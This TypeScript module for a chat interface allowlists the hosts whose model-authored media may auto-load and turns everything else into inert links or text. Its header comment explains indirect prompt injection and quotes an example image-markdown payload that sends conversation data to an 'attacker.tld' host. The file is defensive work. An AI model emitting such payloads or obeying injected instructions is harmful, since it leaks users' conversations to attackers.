/**
 * Which media a chat answer is allowed to AUTO-LOAD.
 *
 * The chat renders model-authored markdown. The model reads attacker-reachable
 * text — crawled pages, web-search results — so an
 * indirect prompt injection can make it emit `![](https://attacker.tld/x?d=…)`.
 * A plain `<img>` fetches that on render: no click, no interaction, and the
 * conversation lands in someone else's access log. Same for `<video>` and for
 * a frame. No `<iframe>` is ever emitted.
 *
 * So: an element that fetches on its own is only ever emitted for a host we
 * trust — our own R2 bucket and site, and the platform CDNs that already appear
 * in an image-bearing column on production (the SAME evidence base as
 * `remotePatterns` in `next.config.ts`). Anything else becomes an inert link the
 * user has to click (see `MarkdownMedia.tsx`), which puts the decision back in
 * front of a human and makes the destination visible first.
 */

import { OWN_MEDIA_HOSTS } from "@/edition/site";

/** Hosts whose media may auto-load. Matches the host itself and its subdomains. */
const ALLOWED_MEDIA_HOSTS = [
  // Our own store (post media, avatars) and the site itself.
  ...OWN_MEDIA_HOSTS,
  // Meta — Threads/Instagram/Facebook media.
  "fbcdn.net",
  "cdninstagram.com",
  "tiktokcdn.com",
  "tiktokcdn-us.com",
  "tiktokcdn-eu.com",
  "pinimg.com",
  "fbsbx.com",
  // X — pbs/abs media.
  "twimg.com",
  "help.x.com",
  // Bluesky.
  "bsky.app",
  // YouTube poster/thumbnail images.
  "i.ytimg.com",
  "img.youtube.com",
  // Seeded fixtures for the browser gate, which runs a production build.
  "test.postory",
] as const;

/**
 * Loopback names. Allowed unconditionally, including over plain http: a
 * request the victim's own browser makes to their own machine cannot reach an
 * attacker's log, so this is not an exfiltration channel — and it keeps local
 * dev and the e2e stack (MinIO stands in for R2 at `minio.e2e.localhost`)
 * rendering media in a production build.
 */
const LOOPBACK_HOSTS = ["localhost", "127.0.0.1", "[::1]", "0.0.0.0"] as const;

export type ChatMediaVerdict =
  /** Allowlisted host + video shape: safe to render as a <video> player. */
  | { kind: "video"; src: string }
  /** Allowlisted host + audio shape: safe to render as an <audio> player. */
  | { kind: "audio"; src: string }
  /** Allowlisted host: safe to render as an <img>. */
  | { kind: "image"; src: string }
  /** Everything else that is still a clickable http(s) URL — inert link only. */
  | { kind: "link"; href: string; host: string }
  /** Not a usable URL at all (data:, javascript:, garbage) — render as text. */
  | { kind: "text"; raw: string };

/** True for a video file extension. */
export function isVideoSrc(src: string): boolean {
  return /\.(mp4|webm|mov|m4v)(\?|#|$)/i.test(src);
}

/** True for an audio file extension. */
export function isAudioSrc(src: string): boolean {
  return /\.(mp3|m4a|wav|ogg|oga|opus|aac|flac)(\?|#|$)/i.test(src);
}

/** True for an image file extension. */
function isImageSrc(src: string): boolean {
  return /\.(png|jpe?g|gif|webp|avif)(\?|#|$)/i.test(src);
}

/**
 * What a file link plays as by its path's extension, else null. The server's
 * list for a ref is `back/app/services/sessions/media_refs.py` `_EXTENSIONS`.
 */
export function mediaKindOf(url: string): "image" | "video" | "audio" | null {
  let path: string;
  try {
    path = new URL(url).pathname;
  } catch {
    return null;
  }
  if (isVideoSrc(path)) return "video";
  if (isAudioSrc(path)) return "audio";
  if (isImageSrc(path)) return "image";
  return null;
}

/** The element for a trusted src: a player for a video or audio file, else an image. */
function trusted(src: string): ChatMediaVerdict {
  if (isVideoSrc(src)) return { kind: "video", src };
  if (isAudioSrc(src)) return { kind: "audio", src };
  return { kind: "image", src };
}

function hostMatches(host: string, suffixes: readonly string[]): boolean {
  return suffixes.some((s) => host === s || host.endsWith(`.${s}`));
}

function isLoopback(host: string): boolean {
  return (
    (LOOPBACK_HOSTS as readonly string[]).includes(host) || host.endsWith(".localhost")
  );
}

/**
 * Decide how one model-supplied `![alt](src)` may be rendered.
 *
 * Returns `null` for an empty src (render nothing at all).
 */
export function classifyChatMedia(rawSrc: string | undefined): ChatMediaVerdict | null {
  const src = (rawSrc ?? "").trim();
  if (!src) return null;

  // Same-origin relative path. `//host/x` is protocol-relative and resolves to
  // a FOREIGN origin, so it must not take this branch.
  if (src.startsWith("/") && !src.startsWith("//")) {
    return trusted(src);
  }

  let url: URL;
  try {
    url = new URL(src);
  } catch {
    return { kind: "text", raw: src };
  }

  const host = url.hostname.toLowerCase();
  const loopback = isLoopback(host);
  // data:, blob:, javascript:, file: — and plain http off-loopback, which would
  // also be mixed content. None of these are ever legitimate chat media.
  if (url.protocol !== "https:" && !(url.protocol === "http:" && loopback)) {
    return { kind: "text", raw: src };
  }

  if (!loopback && !hostMatches(host, ALLOWED_MEDIA_HOSTS)) {
    return { kind: "link", href: url.toString(), host };
  }

  return trusted(src);
}
